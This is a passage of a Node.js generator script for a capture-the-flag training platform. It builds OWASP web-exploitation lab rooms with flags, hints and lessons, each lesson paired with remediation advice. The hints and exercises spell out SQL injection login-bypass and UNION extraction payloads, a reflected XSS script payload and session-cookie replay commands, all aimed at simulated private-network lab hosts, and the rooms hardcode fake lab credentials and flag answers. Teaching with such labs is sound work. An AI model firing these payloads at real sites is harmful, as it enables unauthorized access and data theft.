// ============================================================================
// Batch 2 — Web Exploitation (OWASP Top 10) room generator.
// Creates the standard SDK room files (metadata, machine, objectives, flags,
// tools, vulnerabilities, hints, lesson) plus webapp.yaml for each of the 10
// approved Batch-2 rooms.
//
// Run: node scripts/generate-batch2.mjs
// ============================================================================
import { mkdirSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';

const WEB_DIR = fileURLToPath(new URL('../rooms/web/', import.meta.url));

// ---- shared flag values ----------------------------------------------------
const FLAG_HTTP = 'CA{http_r3qu3sts_4nd_r3sp0ns3s}';
const FLAG_SESSION = 'CA{s3ss10n_f1x4t10n_byp4ss}';
const FLAG_IDOR = 'CA{1d0r_br0k3n_acc3ss_ctrl}';
const FLAG_PRIVESC = 'CA{v3rt1c4l_pr1v_3sc4lat10n}';
const FLAG_SQLI_BASIC = 'CA{sql1_l0g1n_byp4ss_0wn3d}';
const FLAG_SQLI_UNION = 'CA{u_n10n_3xtr4ct10n_m4st3r}';
const FLAG_XSS_REFLECTED = 'CA{r3fl3ct3d_xss_p0p}';
const FLAG_XSS_STORED = 'CA{st0r3d_xss_4dm1n_c00k}';
const FLAG_CSRF = 'CA{csrf_f0rg3d_tr4nsf3r}';
const FLAG_FILEUPLOAD = 'CA{w3bsh3ll_up10ad_rce}';
const FLAG_FINAL_ADMIN = 'CA{f1n4l_l4b_4dm1n_byp4ss}';
const FLAG_FINAL_RCE = 'CA{f1n4l_l4b_wh3sh3ll_rce}';

// ---- shared YAML blocks ----------------------------------------------------
const TOOLS_YAML = `allowed:
  - curl
  - nmap
  - python3
  - sqlmap
  - openssl
  - cat
  - ls
  - grep
  - echo
  - clear
  - help
restricted:
  - rm`;

const USERS_TABLE = `      - name: users
        columns:
          - id
          - username
          - password
          - email
          - role
        rows:
          - - 1
            - admin
            - "s3cur3_4dm1n_pw"
            - admin@dev.local
            - admin
          - - 2
            - bob
            - "b0b_w34k_pw"
            - bob@dev.local
            - user
          - - 3
            - alice
            - "a11ce_w34k_pw"
            - alice@dev.local
            - user`;

const PRODUCTS_TABLE = `      - name: products
        columns:
          - id
          - name
          - price
        rows:
          - - 1
            - "Wireless Mouse"
            - 29.99
          - - 2
            - "Mechanical Keyboard"
            - 89.99
          - - 3
            - "27in Monitor"
            - 219.99`;

const SECRETS_SHOP = `      - name: page_flags
        columns:
          - id
          - title
          - flag_value
        rows:
          - - 1
            - "Admin Panel Secret"
            - "${FLAG_SQLI_UNION}"
          - - 2
            - "API Key"
            - "sk_test_invalid"`;

const yamlEsc = (s) => s.replace(/\\/g, '\\\\').replace(/"/g, '\\"');

// ---- builders --------------------------------------------------------------
function metadataYaml(room) {
  return `id: ${room.id}
name: "${room.name}"
slug: ${room.slug}
description: "${yamlEsc(room.desc)}"
difficulty: ${room.difficulty}
category: web
tags:
${room.tags.map((t) => `  - ${t}`).join('\n')}
estimatedMinutes: 45
points: ${room.points}
author: "Cyber Arena"
version: "1.0.0"
requiredSkills: []
learningOutcomes:
${room.outcomes.map((o) => `  - "${yamlEsc(o)}"`).join('\n')}
`;
}

function machineYaml(room) {
  return `id: machine-${room.host}
name: "${room.name} Lab"
hostname: ${room.host}
os: linux
interfaces:
  - name: eth0
    ip: ${room.ip}
    netmask: 255.255.255.0
ports:
  - number: 22
    protocol: tcp
    state: open
    service: ssh
    version: "OpenSSH 8.2p1"
    banner: ""
  - number: 80
    protocol: tcp
    state: open
    service: http
    version: "Apache/2.4.41"
    banner: ""
services:
  - id: web
    name: http
    displayName: "Apache HTTP Server"
    version: "2.4.41"
    port: 80
    protocol: tcp
    state: open
    banner: ""
    vulnerabilityIds: []
users: []
filesystem:
  type: directory
  name: /
  children:
    - type: directory
      name: var
      children:
        - type: directory
          name: www
          children:
            - type: directory
              name: html
              children:
                - type: file
                  name: index.html
                  content: "<h1>Cyber Arena Training Target</h1>"
                  size: 40
                  modifiedAt: "2024-01-15T10:00:00Z"
                  permissions:
                    owner: root
                    group: root
                    mode: "644"
${room.db}
firewallRules: []
dns: []
environment:
  PATH: "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
installedApps:
  - apache2
  - mysql-server
  - php7.4
  - curl
`;
}

function objectivesYaml(objs) {
  return objs.map((o, i) => `- id: ${o.id}
  title: "${yamlEsc(o.title)}"
  description: "${yamlEsc(o.desc)}"
  type: ${o.type}
  target: ${o.target}
  points: ${o.points}
  order: ${i + 1}`).join('\n\n') + '\n';
}

function flagsYaml(flags) {
  return flags.map((f) => `- id: ${f.id}
  name: "${yamlEsc(f.name)}"
  value: "${yamlEsc(f.value)}"
  type: user
  points: ${f.points}
  location: "${yamlEsc(f.location)}"`).join('\n\n') + '\n';
}

function hintsYaml(hints) {
  return hints.map((h) => `- objectiveId: ${h.id}
  hints:
${h.hints.map((x) => `    - "${yamlEsc(x)}"`).join('\n')}
  cost: ${h.cost}`).join('\n\n') + '\n';
}

function vulnsYaml(vulns) {
  return vulns.map((v) => `- id: ${v.id}
  name: "${yamlEsc(v.name)}"
  description: "${yamlEsc(v.desc)}"
  severity: ${v.severity}
  category: ${v.category}
  location: "${yamlEsc(v.location)}"
  parameters: []
  prerequisites: []
  exploitAction: "${yamlEsc(v.exploitAction)}"
  flagId: ${v.flagId}`).join('\n\n') + '\n';
}

function webappYaml(room) {
  const cfg = room.templateConfig.split('\n').map((l) => `  ${l}`).join('\n');
  return `hostname: ${room.ip}
port: 80
template: ${room.template}
templateConfig:
${cfg}
`;
}

function writeRoom(room) {
  const dir = join(WEB_DIR, room.slug);
  mkdirSync(dir, { recursive: true });
  const files = {
    'metadata.yaml': metadataYaml(room),
    'machine.yaml': machineYaml(room),
    'objectives.yaml': objectivesYaml(room.objectives),
    'flags.yaml': flagsYaml(room.flags),
    'tools.yaml': TOOLS_YAML + '\n',
    'vulnerabilities.yaml': vulnsYaml(room.vulns),
    'hints.yaml': hintsYaml(room.hints),
    'lesson.md': room.lesson,
    'webapp.yaml': webappYaml(room),
  };
  for (const [name, content] of Object.entries(files)) {
    writeFileSync(join(dir, name), content);
  }
  console.log(`generated: ${room.slug}`);
}

// ============================================================================
// ROOM DEFINITIONS
// ============================================================================
const DB_WEBAPP = `databases:
  - engine: mysql
    port: 3306
    name: webapp
    username: root
    password: "toor"
    tables:
${USERS_TABLE}
${PRODUCTS_TABLE}
${SECRETS_SHOP}`;

const DB_SHOP = `databases:
  - engine: mysql
    port: 3306
    name: shop
    username: root
    password: "toor"
    tables:
${PRODUCTS_TABLE}
${SECRETS_SHOP}`;

const DB_NONE = 'databases: []';

const rooms = [
  // =====================================================================
  // 1. HTTP Requests & Responses
  // =====================================================================
  {
    slug: 'http-requests-responses',
    id: 'room-http-requests-responses',
    name: 'HTTP Requests & Responses',
    host: 'http-explorer', ip: '10.10.20.10', difficulty: 'easy', points: 150,
    desc: 'HTTP is the vocabulary of the web. Learn every request method, status code, header, and redirect while probing a purposely verbose web server.',
    tags: ['web', 'http', 'requests', 'status-codes', 'headers', 'owasp'],
    outcomes: ['Send requests with different HTTP methods', 'Interpret HTTP status codes', 'Read and send request headers', 'Follow and reason about redirects'],
    template: 'vuln-http-explorer',
    templateConfig: `appName: "CyberCorp HTTP Lab"
flag: "${FLAG_HTTP}"`,
    db: DB_NONE,
    objectives: [
      { id: 'obj-explore', title: 'Fetch the homepage', desc: 'Send a first request to the web server and read the response.', type: 'command-executed', target: 'curl http://10.10.20.10/', points: 25 },
      { id: 'obj-headers', title: 'Read the raw headers', desc: 'Use the -i flag to print the HTTP response headers together with the body.', type: 'command-executed', target: 'curl -i http://10.10.20.10/', points: 25 },
      { id: 'obj-500', title: 'Trigger an error that leaks data', desc: 'Force a 500 Internal Server Error that spills application configuration.', type: 'flag-captured', target: 'flag-http', points: 50 },
      { id: 'obj-method', title: 'Send a POST request', desc: 'Write data to the /notes resource using the POST method.', type: 'command-executed', target: '10.10.20.10/notes', points: 25 },
      { id: 'obj-debug', title: 'Use a custom header', desc: 'Send the X-Debug: on header to unlock the /debug endpoint.', type: 'flag-captured', target: 'flag-http-debug', points: 25 },
    ],
    flags: [
      { id: 'flag-http', name: 'Error Page Flag', value: FLAG_HTTP, points: 50, location: 'Leaked by the /crash 500 error page' },
      { id: 'flag-http-debug', name: 'Debug Endpoint Flag', value: FLAG_HTTP, points: 25, location: 'Returned by /debug when X-Debug: on is set' },
    ],
    hints: [
      { id: 'obj-explore', hints: ['curl http://10.10.20.10/', 'The homepage links to the other endpoints.'], cost: 2 },
      { id: 'obj-headers', hints: ['curl -i prints status line and headers.', 'Compare with curl -I which sends HEAD.'], cost: 3 },
      { id: 'obj-500', hints: ['Visit /crash to force a 500.', 'The stack trace leaks config.lock - that is the flag.'], cost: 4 },
      { id: 'obj-method', hints: ['Use -X POST to change the method.', 'POST /notes with -d note=hello.'], cost: 3 },
      { id: 'obj-debug', hints: ['Try curl http://10.10.20.10/debug and read the hint it gives.', 'Send: curl -H "X-Debug: on" http://10.10.20.10/debug'], cost: 4 },
    ],
    vulns: [
      { id: 'info-leak-500', name: 'Sensitive Data Exposure via Error Page', desc: 'The /crash endpoint returns a 500 error page that leaks the application lock value (a flag).', severity: 'medium', category: 'information-disclosure', location: '/crash', exploitAction: 'Request /crash to read the leaked configuration flag.', flagId: 'flag-http' },
      { id: 'header-gated-debug', name: 'Debug Endpoint Guarded by Client Header', desc: 'The /debug endpoint is protected only by a client-supplied X-Debug header, giving anyone who knows the header full access.', severity: 'low', category: 'security-misconfiguration', location: '/debug', exploitAction: 'Send X-Debug: on to retrieve the flag.', flagId: 'flag-http-debug' },
    ],
    lesson: `# HTTP Requests & Responses

## Concept: the request

A request is a block of text a client sends to a server:

    GET /dashboard?page=2 HTTP/1.1
    Host: example.com
    User-Agent: curl/8.0
    Cookie: session=abc

- **Request line**: METHOD + path + query string + HTTP version.
- **Headers**: key-value metadata. Host, User-Agent, Cookie are common.
- **Body** (optional): data sent with POST/PUT.

## Concept: the response

The server answers with a status line, headers, and a body:

    HTTP/1.1 200 OK
    Content-Type: text/html

    <h1>Welcome</h1>

**Status codes** you must recognize:
- 2xx success: 200 OK, 201 Created, 204 No Content
- 3xx redirection: 301 Moved Permanently, 302 Found
- 4xx client error: 400 Bad Request, 401 Unauthorized, 403 Forbidden, 404 Not Found
- 5xx server error: 500 Internal Server Error

## Exercise

1. Fetch the homepage: \`curl http://10.10.20.10/\`
2. See the headers: \`curl -i http://10.10.20.10/\`
3. Break something: \`curl http://10.10.20.10/crash\` — the 500 page leaks a flag.
4. Change the method: \`curl -X POST -d "note=hi" http://10.10.20.10/notes\`
5. Use a custom header: \`curl -H "X-Debug: on" http://10.10.20.10/debug\`

## Remediation

- Error pages must never expose stack traces or configuration.
- Debug features should be disabled in production, not hidden behind a client-supplied header.
- Validate every HTTP method your endpoints accept.

## Recap

- Methods: GET, POST, PUT, DELETE, OPTIONS.
- Status codes tell you what happened.
- Headers carry metadata — and servers trusting them blindly is a vulnerability.
`,
  },

  // =====================================================================
  // 2. Cookies and Sessions
  // =====================================================================
  {
    slug: 'cookies-and-sessions',
    id: 'room-cookies-and-sessions',
    name: 'Cookies and Sessions',
    host: 'session-lab', ip: '10.10.20.11', difficulty: 'easy', points: 120,
    desc: 'HTTP is stateless, so servers use cookies and sessions to remember you. Learn how Set-Cookie works, how to replay a cookie, and how predictable session ids enable session fixation.',
    tags: ['web', 'cookies', 'sessions', 'authentication', 'session-fixation', 'owasp'],
    outcomes: ['Explain how cookies persist state over HTTP', 'Use curl to set, read, and replay cookies', 'Identify predictable session identifiers', 'Understand session fixation and how to prevent it'],
    template: 'vuln-session',
    templateConfig: `appName: "Session Lab"
flag: "${FLAG_SESSION}"
database: webapp`,
    db: DB_WEBAPP,
    objectives: [
      { id: 'obj-login', title: 'Log in and capture your session', desc: 'Log in as the admin user and watch the server set a session cookie.', type: 'command-executed', target: '10.10.20.11/login', points: 30 },
      { id: 'obj-profile', title: 'Replay your session cookie', desc: 'Present the session cookie to /profile so the server recognizes you.', type: 'command-executed', target: 'curl -b "session=sess_admin" http://10.10.20.11/profile', points: 30 },
      { id: 'obj-admin', title: 'Reach the admin panel', desc: 'Use the admin session to access a protected area.', type: 'flag-captured', target: 'flag-session', points: 60 },
    ],
    flags: [
      { id: 'flag-session', name: 'Admin Session Flag', value: FLAG_SESSION, points: 60, location: 'Returned by the /admin page when using an admin session' },
    ],
    hints: [
      { id: 'obj-login', hints: ['The admin password is in the database (admin / s3cur3_4dm1n_pw).', 'curl -X POST -d "username=admin&password=s3cur3_4dm1n_pw" http://10.10.20.11/login'], cost: 3 },
      { id: 'obj-profile', hints: ['The server told you your session id: sess_admin.', 'Replay it with: curl -b "session=sess_admin" http://10.10.20.11/profile'], cost: 3 },
      { id: 'obj-admin', hints: ['The admin page requires an authenticated admin session.', 'Try: curl -b "session=sess_admin" http://10.10.20.11/admin'], cost: 4 },
    ],
    vulns: [
      { id: 'session-fixation', name: 'Session Fixation / Predictable Session IDs', desc: 'The server accepts a session id chosen by the client and derives ids from the username, so an attacker can pre-set or guess a victim\'s session.', severity: 'high', category: 'session-management', location: '/login', exploitAction: 'Replay a known session cookie (sess_admin) to assume the admin session.', flagId: 'flag-session' },
    ],
    lesson: `# Cookies and Sessions

## Concept: why sessions exist

HTTP is **stateless** — each request is independent. To remember you, the server:
1. Creates a **session** (server-side memory) with your data.
2. Hands you a **cookie** (a tiny client-side token) that references it.

Your browser stores the cookie and automatically sends it back on every request. The server looks up the session id and knows who you are.

## Concept: Set-Cookie and Cookie headers

The server sets a cookie with a **Set-Cookie** response header:

    HTTP/1.1 200 OK
    Set-Cookie: session=sess_admin; HttpOnly; Path=/

Your client then sends it back:

    Cookie: session=sess_admin

With curl you control this directly:
- Save cookies: \`curl -c jar.txt ...\`
- Send cookies: \`curl -b "session=sess_admin" ...\`

## Concept: session fixation

Session ids must be **unpredictable** and **server-generated**. This lab is broken on purpose:

- The id is derived from the username: \`sess_<user>\`.
- The server **reuses any cookie value you send**.

That is **session fixation**: an attacker can plant a known session id and wait for the victim to log in with it, then reuse the same id to become them.

## Exercise

1. Log in as admin:
   \`\`\`
   curl -X POST -d "username=admin&password=s3cur3_4dm1n_pw" http://10.10.20.11/login
   \`\`\`
   Notice the session id is predictable: \`sess_admin\`.
2. Replay it:
   \`\`\`
   curl -b "session=sess_admin" http://10.10.20.11/profile
   \`\`\`
3. Now visit the admin area with the same cookie:
   \`\`\`
   curl -b "session=sess_admin" http://10.10.20.11/admin
   \`\`\`

## Remediation

- Generate session ids with a strong CSPRNG (32+ random bytes).
- Never accept a session id supplied by the client.
- Regenerate the session id after login (prevent fixation).
- Set HttpOnly, Secure, and SameSite on cookies.

## Recap

- Cookies persist state; sessions hold data server-side.
- A predictable or client-controlled session id means authentication can be hijacked.
- Always verify server-side that sessions are regenerated after privilege changes.
`,
  },

  // =====================================================================
  // 3. Authentication & Authorization
  // =====================================================================
  {
    slug: 'authentication-and-authorization',
    id: 'room-authentication-and-authorization',
    name: 'Authentication & Authorization',
    host: 'authz-lab', ip: '10.10.20.12', difficulty: 'easy', points: 150,
    desc: "Authentication proves who you are; authorization decides what you may do. Break both: guess default admin credentials, read another user's profile through IDOR, and escalate privileges.",
    tags: ['web', 'authentication', 'authorization', 'idor', 'privilege-escalation', 'owasp'],
    outcomes: ['Distinguish authentication from authorization', "Exploit an IDOR to access another user's object", 'Perform vertical privilege escalation', 'Apply the principle of least privilege'],
    template: 'vuln-authz',
    templateConfig: `appName: "Employee Portal"
flagIdor: "${FLAG_IDOR}"
flagAdmin: "${FLAG_PRIVESC}"
database: webapp`,
    db: DB_WEBAPP,
    objectives: [
      { id: 'obj-login', title: 'Log in with default credentials', desc: 'Log in to the employee portal using the admin account.', type: 'command-executed', target: '10.10.20.12/login', points: 30 },
      { id: 'obj-idor', title: 'Read another profile (IDOR)', desc: 'Fetch an employee profile you should not have access to and read the flag inside it.', type: 'flag-captured', target: 'flag-idor', points: 60 },
      { id: 'obj-privesc', title: 'Escalate to the admin console', desc: 'Present an admin session to the /admin console and capture the flag.', type: 'flag-captured', target: 'flag-admin', points: 60 },
    ],
    flags: [
      { id: 'flag-idor', name: 'IDOR Flag', value: FLAG_IDOR, points: 60, location: 'Hidden inside employee profile id=1' },
      { id: 'flag-admin', name: 'Privilege Escalation Flag', value: FLAG_PRIVESC, points: 60, location: 'Returned by the /admin console' },
    ],
    hints: [
      { id: 'obj-login', hints: ['The docs say admin credentials were left at defaults.', 'admin / s3cur3_4dm1n_pw'], cost: 3 },
      { id: 'obj-idor', hints: ['Profile pages use an id parameter: /profile?id=N.', 'Profile id=1 is the System Administrator.'], cost: 4 },
      { id: 'obj-privesc', hints: ['Your role is stored in the session.', 'Log in as admin, then GET /admin with the session cookie.'], cost: 4 },
    ],
    vulns: [
      { id: 'broken-access-control-idor', name: 'IDOR (Insecure Direct Object Reference)', desc: 'The /profile endpoint trusts the id query parameter and does not verify the requester owns the resource.', severity: 'high', category: 'broken-access-control', location: '/profile?id=1', exploitAction: 'Request /profile?id=1 to read a protected profile and its flag.', flagId: 'flag-idor' },
      { id: 'broken-access-control-privesc', name: 'Vertical Privilege Escalation', desc: 'The /admin console checks the role stored in a predictable session id, allowing an admin to impersonate themselves but also proving the role model is the only control.', severity: 'high', category: 'broken-access-control', location: '/admin', exploitAction: 'Log in as admin and access /admin to capture the flag.', flagId: 'flag-admin' },
    ],
    lesson: `# Authentication & Authorization

## Concept: two different questions

- **Authentication** = who are you? (login, credentials, session)
- **Authorization** = what may you do? (roles, permissions, object ownership)

Apps frequently authenticate users correctly but get authorization wrong. That is a broken-access-control vulnerability — the #1 item on the OWASP Top 10.

## Concept: IDOR

**IDOR** (Insecure Direct Object Reference) is when an endpoint trusts an identifier a user controls:

    GET /profile?id=1

If the server never checks "does this user own profile 1?", you can read anyone's data just by changing the number.

## Concept: privilege escalation

- **Horizontal**: you access another user with the same role.
- **Vertical**: you access a resource for a higher role (e.g. user -> admin).

## Exercise

1. Log in as admin:
   \`\`\`
   curl -X POST -d "username=admin&password=s3cur3_4dm1n_pw" http://10.10.20.12/login
   \`\`\`
   Your session id is \`sess_admin\`.
2. Browse profiles without logging in — is there an access check?
   \`\`\`
   curl http://10.10.20.12/profile?id=1
   \`\`\`
   Profile 1 belongs to the System Administrator and contains a flag.
3. Reach the admin console:
   \`\`\`
   curl -b "session=sess_admin" http://10.10.20.12/admin
   \`\`\`

## Remediation

- Enforce authorization on every request — never trust client input for object ids.
- Use a single authorization layer (not scattered \`if role == admin\` checks).
- Apply the principle of least privilege and test with an IDOR audit.

## Recap

- Authentication != authorization.
- IDOR: tamper with object identifiers.
- Always authorize at the object and function level, server-side.
`,
  },

  // =====================================================================
  // 4. SQL Injection (Basic)
  // =====================================================================
  {
    slug: 'sql-injection-basics',
    id: 'room-sql-injection-basics',
    name: 'SQL Injection (Basic)',
    host: 'sqli-lab', ip: '10.10.20.13', difficulty: 'medium', points: 140,
    desc: 'The classic web bug. A login form builds its SQL query by concatenating your input, letting you comment out the password check and log in as the first user in the database.',
    tags: ['web', 'sqli', 'injection', 'database', 'owasp'],
    outcomes: ['Explain how string concatenation creates SQL injection', 'Break an authentication query with an OR payload', 'Understand comment syntax to neutralize the rest of the query', 'Describe parameterized queries as the fix'],
    template: 'vuln-sqli',
    templateConfig: `title: "Vulnerable Corp"
database: webapp
flag: "${FLAG_SQLI_BASIC}"`,
    db: DB_WEBAPP,
    objectives: [
      { id: 'obj-enum', title: 'Enumerate the target', desc: 'Scan the target to find the open web service.', type: 'command-executed', target: 'nmap -sV 10.10.20.13', points: 30 },
      { id: 'obj-explore', title: 'Explore the web application', desc: 'Fetch the homepage and find the login page.', type: 'command-executed', target: 'curl http://10.10.20.13/', points: 30 },
      { id: 'obj-bypass', title: 'Bypass login with SQL injection', desc: 'Log in without a valid password and obtain the admin session flag.', type: 'flag-captured', target: 'flag-sqli', points: 80 },
    ],
    flags: [
      { id: 'flag-sqli', name: 'Login Bypass Flag', value: FLAG_SQLI_BASIC, points: 80, location: 'Returned after a successful SQLi login bypass as admin' },
    ],
    hints: [
      { id: 'obj-enum', hints: ['nmap -sV 10.10.20.13', 'Port 80 should be open with an HTTP service.'], cost: 3 },
      { id: 'obj-explore', hints: ['curl http://10.10.20.13/', 'The /login page submits to POST /login.'], cost: 3 },
      { id: 'obj-bypass', hints: ['The query is: SELECT * FROM users WHERE username=... AND password=...', "Close the username quote, then force the condition true: username=' OR 1=1 --", "Use: curl -X POST -d \"username=' OR 1=1 --&password=x\" http://10.10.20.13/login"], cost: 5 },
    ],
    vulns: [
      { id: 'sqli-login-bypass', name: 'SQL Injection in Login', desc: 'The login query concatenates raw input: SELECT * FROM users WHERE username=... AND password=..., allowing authentication bypass.', severity: 'critical', category: 'injection', location: '/login', exploitAction: 'Inject an OR 1=1 payload and comment out the password check to log in as the first user.', flagId: 'flag-sqli' },
    ],
    lesson: `# SQL Injection (Basic)

## Concept: how the query is built

The login form builds SQL by concatenation:

    SELECT * FROM users
    WHERE username='INPUT1' AND password='INPUT2'

Type \`alice\` and \`secret\` and the server runs a perfect, harmless query. But what if \`INPUT1\` is not a username at all?

## Concept: breaking out of the string

Everything between the quotes is treated as **data**. Quotes in your input are treated as **code**. Try:

    username = ' OR 1=1 -- 

The query becomes:

    SELECT * FROM users
    WHERE username='' OR 1=1 -- ' AND password='x'

- \`username=''\` is false.
- \`OR 1=1\` is **always true**, so the whole WHERE clause passes for every row.
- \`--\` is an SQL comment: everything after it is ignored, killing the password check.

The query returns the **first row in users** — often the admin.

## Exercise

1. Scan: \`nmap -sV 10.10.20.13\`
2. Browse: \`curl http://10.10.20.13/\`
3. Exploit:
   \`\`\`
   curl -X POST -d "username=' OR 1=1 --&password=x" http://10.10.20.13/login
   \`\`\`
   The response proves you are logged in as admin — and contains the flag.

## Remediation

- Use **parameterized queries / prepared statements** — input is data, never code.
- Validate and whitelist input types.
- Run the database with the least privilege needed.

## Recap

- SQL injection = attacker input reinterpreted as SQL.
- \`' OR 1=1 --\` bypasses login checks.
- Prepared statements are the fix; escaping and blacklists are not enough.
`,
  },

  // =====================================================================
  // 5. SQL Injection (Advanced)
  // =====================================================================
  {
    slug: 'sql-injection-advanced',
    id: 'room-sql-injection-advanced',
    name: 'SQL Injection (Advanced)',
    host: 'sqli-union', ip: '10.10.20.14', difficulty: 'medium', points: 160,
    desc: 'UNION-based SQL injection lets you read data from other tables. Enumerate the column count with ORDER BY, then union your own SELECT against the database to pull out a secret flag.',
    tags: ['web', 'sqli', 'union', 'database', 'owasp'],
    outcomes: ['Enumerate columns with ORDER BY', 'Write a UNION SELECT payload', 'Extract data from another table', 'Use information_schema-style thinking to map the schema'],
    template: 'vuln-sqli-union',
    templateConfig: `appName: "MegaShop Search"
database: shop`,
    db: DB_SHOP,
    objectives: [
      { id: 'obj-probe', title: 'Probe the product search', desc: 'Fetch a product by id and observe how the id is reflected in the SQL query.', type: 'command-executed', target: '10.10.20.14/products', points: 40 },
      { id: 'obj-columns', title: 'Enumerate the column count', desc: 'Use ORDER BY to discover how many columns the query returns.', type: 'command-executed', target: 'ORDER BY 1', points: 40 },
      { id: 'obj-union', title: 'Extract data with UNION', desc: 'Use a UNION SELECT to read the flag from another table.', type: 'flag-captured', target: 'flag-union', points: 80 },
    ],
    flags: [
      { id: 'flag-union', name: 'UNION Extraction Flag', value: FLAG_SQLI_UNION, points: 80, location: 'Stored in the page_flags table of the shop database' },
    ],
    hints: [
      { id: 'obj-probe', hints: ['curl http://10.10.20.14/products?id=1', 'The query is SELECT * FROM products WHERE id=...'], cost: 3 },
      { id: 'obj-columns', hints: ['ORDER BY N fails when N exceeds the column count.', 'Try id=1 ORDER BY 3 and id=1 ORDER BY 4.'], cost: 4 },
      { id: 'obj-union', hints: ['UNION SELECT must match the column count.', 'Read from page_flags: 1 UNION SELECT 1,title,flag_value FROM page_flags', 'Full payload: id=1 UNION SELECT 1,title,flag_value FROM page_flags'], cost: 5 },
    ],
    vulns: [
      { id: 'sqli-union-extraction', name: 'UNION-based SQL Injection', desc: 'The product search interpolates the id parameter into the WHERE clause, and UNION is not blocked, allowing data extraction from other tables.', severity: 'critical', category: 'injection', location: '/products', exploitAction: 'Use ORDER BY to find the column count, then UNION SELECT the flag_value column from page_flags.', flagId: 'flag-union' },
    ],
    lesson: `# SQL Injection (Advanced)

## Concept: the query behind the search

    SELECT * FROM products WHERE id='INPUT'

Injection is identical in spirit to the login room, but now you will *read other tables* instead of just bypassing a check.

## Concept: find the column count with ORDER BY

\`ORDER BY N\` sorts by column number N. If N is bigger than the number of columns, the database errors — so you can count columns by trial:

    id=1 ORDER BY 1   (ok)
    id=1 ORDER BY 2   (ok)
    id=1 ORDER BY 3   (ok)
    id=1 ORDER BY 4   (error!)  -> the query has 3 columns

## Concept: UNION SELECT

\`UNION\` appends the rows of a second SELECT to the first. Both selects must return the same number of columns. That is why you counted them first:

    id=1 UNION SELECT 1,title,flag_value FROM page_flags

The products table has 3 columns, so the union supplies 3 values. Column 2 shows up where \`title\` would be; column 3 where the price would be.

## Exercise

1. Probe: \`curl http://10.10.20.14/products?id=1\`
2. Count columns with \`ORDER BY\` (hint: it is 3).
3. Extract the flag:
   \`\`\`
   curl "http://10.10.20.14/products?id=1 UNION SELECT 1,title,flag_value FROM page_flags"
   \`\`\`

## Remediation

- Prepared statements with bound parameters — everywhere, including ORDER BY and identifiers (whitelist them).
- Least-privilege database accounts.
- Filter/block UNION in the ORM or via parameterization.

## Recap

- ORDER BY reveals the column count.
- UNION appends rows from another SELECT of matching width.
- Sensitive data in the database is reachable when input becomes SQL.
`,
  },

  // =====================================================================
  // 6. XSS (Reflected)
  // =====================================================================
  {
    slug: 'xss-reflected',
    id: 'room-xss-reflected',
    name: 'Cross-Site Scripting (Reflected)',
    host: 'xss-reflect', ip: '10.10.20.15', difficulty: 'medium', points: 120,
    desc: 'Your input is echoed back into the page without escaping. Drop a script payload into the search box and watch the lab confirm it executed in the browser.',
    tags: ['web', 'xss', 'reflected-xss', 'client-side', 'owasp'],
    outcomes: ['Explain reflected XSS', 'Identify unescaped output sinks', 'Construct a script payload that executes', 'Apply output encoding to fix it'],
    template: 'vuln-xss-reflected',
    templateConfig: `appName: "SearchReflect"
flag: "${FLAG_XSS_REFLECTED}"`,
    db: DB_NONE,
    objectives: [
      { id: 'obj-search', title: 'Use the search feature', desc: 'Submit a normal search term and see it reflected in the results page.', type: 'command-executed', target: '10.10.20.15/search', points: 40 },
      { id: 'obj-xss', title: 'Execute a script payload', desc: 'Submit a script payload in the search parameter and capture the flag it unlocks.', type: 'flag-captured', target: 'flag-xss-refl', points: 80 },
    ],
    flags: [
      { id: 'flag-xss-refl', name: 'Reflected XSS Flag', value: FLAG_XSS_REFLECTED, points: 80, location: 'Returned by the search results page when a script payload executes' },
    ],
    hints: [
      { id: 'obj-search', hints: ['curl http://10.10.20.15/search?q=hello', 'The value appears in the response body.'], cost: 3 },
      { id: 'obj-xss', hints: ['The page reflects your input without encoding.', 'Submit a value containing <script> — the lab detects it and shows the flag.', 'Try: curl http://10.10.20.15/search?q=<script>alert(1)</script>'], cost: 5 },
    ],
    vulns: [
      { id: 'xss-reflected', name: 'Reflected Cross-Site Scripting', desc: 'The search term is reflected into the HTML response without output encoding, so a <script> payload executes in the victim browser.', severity: 'medium', category: 'xss', location: '/search?q=', exploitAction: 'Submit a <script> payload in the q parameter to execute script and retrieve the flag.', flagId: 'flag-xss-refl' },
    ],
    lesson: `# Cross-Site Scripting (Reflected)

## Concept: what is reflected XSS

The search page echoes your input straight into the page:

    You searched for: <strong>INPUT</strong>

If INPUT is \`<script>alert(1)</script>\`, the browser treats it as **code**, not text. The script runs in the context of the site.

Reflected XSS means the payload lives only in the *request* (e.g. the URL) and is reflected back. It needs a victim to click a crafted link.

## Concept: why it matters

JavaScript running on the target site can:
- Steal cookies (session hijacking).
- Read page contents, keylog, redirect.
- Perform actions as the user (combining with CSRF).

## Exercise

1. Search normally: \`curl http://10.10.20.15/search?q=hello\`
2. Inject a script:
   \`\`\`
   curl "http://10.10.20.15/search?q=<script>alert(1)</script>"
   \`\`\`
   The lab confirms the script executed and returns the flag.

## Remediation

- **Output-encode** all data before placing it in HTML (use context-appropriate encoding).
- Escape \`< > & " '\` at minimum.
- Prefer frameworks that auto-encode, and add a CSP.

## Recap

- Reflected XSS = input echoed into the page and executed.
- Never trust user input; always encode on output.
- Test every input that appears in a response body.
`,
  },

  // =====================================================================
  // 7. XSS (Stored)
  // =====================================================================
  {
    slug: 'xss-stored',
    id: 'room-xss-stored',
    name: 'Cross-Site Scripting (Stored)',
    host: 'xss-stored', ip: '10.10.20.16', difficulty: 'medium', points: 120,
    desc: 'Stored XSS persists. Plant a script inside a guestbook comment, then wait for the admin review page to render it — and steal the admin session flag.',
    tags: ['web', 'xss', 'stored-xss', 'client-side', 'owasp'],
    outcomes: ['Explain stored (persistent) XSS', 'Post a payload that survives server-side', 'Trigger the payload via an admin page', 'Sanitize user content to prevent stored XSS'],
    template: 'vuln-xss-stored',
    templateConfig: `appName: "Guestbook"
flag: "${FLAG_XSS_STORED}"`,
    db: DB_NONE,
    objectives: [
      { id: 'obj-comment', title: 'Post a guestbook comment', desc: 'Submit a comment to the guestbook so it is stored server-side.', type: 'command-executed', target: '10.10.20.16/guestbook', points: 40 },
      { id: 'obj-stored', title: 'Make the admin execute your payload', desc: 'Plant a script payload in a comment and view the admin review page that renders it.', type: 'flag-captured', target: 'flag-xss-stored', points: 80 },
    ],
    flags: [
      { id: 'flag-xss-stored', name: 'Stored XSS Flag', value: FLAG_XSS_STORED, points: 80, location: 'Returned by the /admin review page when a stored comment contains a script' },
    ],
    hints: [
